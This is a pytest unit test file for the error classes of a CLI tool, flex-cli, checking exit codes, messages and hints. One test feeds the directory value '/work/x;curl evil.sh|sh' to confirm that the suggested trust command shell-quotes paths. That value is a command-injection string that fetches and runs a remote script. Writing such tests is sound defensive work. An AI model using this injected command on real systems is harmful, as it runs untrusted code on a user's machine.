import inspect
from pathlib import Path

import pytest

from flex_cli.core import errors
from flex_cli.core.errors import (
    CommandFailed,
    CommandNotFound,
    ConfigurationError,
    ConfigurationErrors,
    FlexCliError,
    Interrupted,
    NotTrustedError,
    UsageError,
    exit_code_for,
)

pytestmark = pytest.mark.unit

CONFIG_FILE = Path("project/.flex-cli/config/commands.yaml")
PROJECT = Path("/work/project")

EXIT_CODES = [
    pytest.param(FlexCliError("failed"), 1, id="FlexCliError"),
    pytest.param(UsageError("no such option: --colour"), 2, id="UsageError"),
    pytest.param(
        ConfigurationError("unknown kind", file=CONFIG_FILE, line=3, key_path="a.kind"),
        2,
        id="ConfigurationError",
    ),
    pytest.param(
        ConfigurationErrors(
            [ConfigurationError("unknown kind", file=CONFIG_FILE, line=3)]
        ),
        2,
        id="ConfigurationErrors",
    ),
    pytest.param(NotTrustedError(PROJECT), 2, id="NotTrustedError"),
    pytest.param(CommandFailed(3), 3, id="CommandFailed"),
    pytest.param(CommandNotFound("deploy"), 127, id="CommandNotFound"),
    pytest.param(Interrupted(), 130, id="Interrupted"),
]


def test_every_error_class_has_an_exit_code_case() -> None:
    classes = {
        cls
        for _, cls in inspect.getmembers(errors, inspect.isclass)
        if issubclass(cls, FlexCliError)
    }

    assert classes == {type(case.values[0]) for case in EXIT_CODES}


@pytest.mark.parametrize(("error", "exit_code"), EXIT_CODES)
def test_exit_code_of_every_error_class(error: FlexCliError, exit_code: int) -> None:
    assert error.exit_code == exit_code


@pytest.mark.parametrize(("error", "exit_code"), EXIT_CODES)
def test_exit_code_for_an_error_is_its_exit_code(
    error: FlexCliError, exit_code: int
) -> None:
    assert exit_code_for(error) == exit_code


@pytest.mark.parametrize("child_exit_code", [1, 2, 3, 126, 255])
def test_command_failed_exits_with_the_child_exit_code(child_exit_code: int) -> None:
    error = CommandFailed(child_exit_code)

    assert exit_code_for(error) == child_exit_code
    assert str(error) == f"Command failed with exit code {child_exit_code}"


def test_an_error_has_no_hint_by_default() -> None:
    assert FlexCliError("failed").hint is None


def test_an_error_carries_its_message_and_hint() -> None:
    error = UsageError(
        "ansible isn't installed", hint='pip install "flex-cli[ansible]"'
    )

    assert str(error) == "ansible isn't installed"
    assert error.hint == 'pip install "flex-cli[ansible]"'


def test_configuration_error_names_the_file_line_and_key_path() -> None:
    error = ConfigurationError(
        "unknown kind 'deploy'", file=CONFIG_FILE, line=12, key_path="commands.up.kind"
    )

    assert str(error) == (
        "project/.flex-cli/config/commands.yaml:12: commands.up.kind: "
        "unknown kind 'deploy'"
    )
    assert (error.file, error.line, error.key_path) == (
        CONFIG_FILE,
        12,
        "commands.up.kind",
    )


def test_configuration_error_without_a_key_path_names_the_file_and_line() -> None:
    error = ConfigurationError(
        "mapping values aren't allowed here", file=CONFIG_FILE, line=4
    )

    assert str(error) == (
        "project/.flex-cli/config/commands.yaml:4: mapping values aren't allowed here"
    )
    assert error.key_path is None


def test_configuration_errors_report_every_error_one_per_line() -> None:
    first = ConfigurationError(
        "must be a list", file=CONFIG_FILE, line=4, key_path="commands.up.run"
    )
    second = ConfigurationError(
        "unknown key 'descripton'",
        file=CONFIG_FILE,
        line=9,
        key_path="commands.down",
        hint="Did you mean 'description'?",
    )

    error = ConfigurationErrors([first, second])

    assert error.errors == (first, second)
    assert str(error) == (
        "project/.flex-cli/config/commands.yaml:4: commands.up.run: must be a list\n"
        "project/.flex-cli/config/commands.yaml:9: commands.down: "
        "unknown key 'descripton'"
    )
    assert error.hint is None


def test_configuration_errors_need_an_error() -> None:
    with pytest.raises(ValueError, match="at least one error"):
        ConfigurationErrors([])


def test_not_trusted_error_hints_at_trusting_the_directory() -> None:
    error = NotTrustedError(PROJECT)

    assert error.directory == PROJECT
    assert str(error) == "/work/project is not trusted"
    assert error.hint == "flex-cli trust /work/project"


def test_not_trusted_error_accepts_a_message() -> None:
    error = NotTrustedError(PROJECT, "tools.py in /work/project is not trusted")

    assert str(error) == "tools.py in /work/project is not trusted"
    assert error.hint == "flex-cli trust /work/project"


@pytest.mark.parametrize(
    ("directory", "hint"),
    [
        pytest.param(
            "/Users/me/My Projects/app",
            "flex-cli trust '/Users/me/My Projects/app'",
            id="space",
        ),
        pytest.param(
            "/work/x;curl evil.sh|sh",
            "flex-cli trust '/work/x;curl evil.sh|sh'",
            id="semicolon",
        ),
    ],
)
def test_not_trusted_error_quotes_the_directory_in_the_hint(
    directory: str, hint: str
) -> None:
    # Users paste the hint into a shell: the directory must stay one word.
    assert NotTrustedError(Path(directory)).hint == hint


def test_command_not_found_names_the_executable() -> None:
    error = CommandNotFound("docker-compose", hint="Install Docker Compose")

    assert error.executable == "docker-compose"
    assert str(error) == "docker-compose: command not found"
    assert error.hint == "Install Docker Compose"


@pytest.mark.parametrize(
    ("error", "message"),
    [
        pytest.param(CommandFailed(3, "deploy failed"), "deploy failed", id="failed"),
        pytest.param(
            CommandNotFound("deploy", "./deploy doesn't exist"),
            "./deploy doesn't exist",
            id="not-found",
        ),
        pytest.param(Interrupted("Cancelled"), "Cancelled", id="interrupted"),
    ],
)
def test_a_message_replaces_the_default_message(
    error: FlexCliError, message: str
) -> None:
    assert str(error) == message


def test_interrupted_has_a_default_message() -> None:
    assert str(Interrupted()) == "Interrupted"


def test_keyboard_interrupt_exits_130() -> None:
    assert exit_code_for(KeyboardInterrupt()) == 130


@pytest.mark.parametrize(
    ("code", "exit_code"),
    [
        pytest.param(None, 0, id="none"),
        pytest.param(0, 0, id="zero"),
        pytest.param(4, 4, id="int"),
        pytest.param(True, 1, id="bool"),
        pytest.param("fatal: no configuration", 1, id="message"),
    ],
)
def test_system_exit_exits_with_its_code(code: object, exit_code: int) -> None:
    result = exit_code_for(SystemExit(code))

    assert result == exit_code
    assert type(result) is int


@pytest.mark.parametrize(
    "error",
    [
        pytest.param(RuntimeError("boom"), id="RuntimeError"),
        pytest.param(OSError(13, "Permission denied"), id="OSError"),
        pytest.param(GeneratorExit(), id="BaseException"),
    ],
)
def test_any_other_error_exits_1(error: BaseException) -> None:
    assert exit_code_for(error) == 1
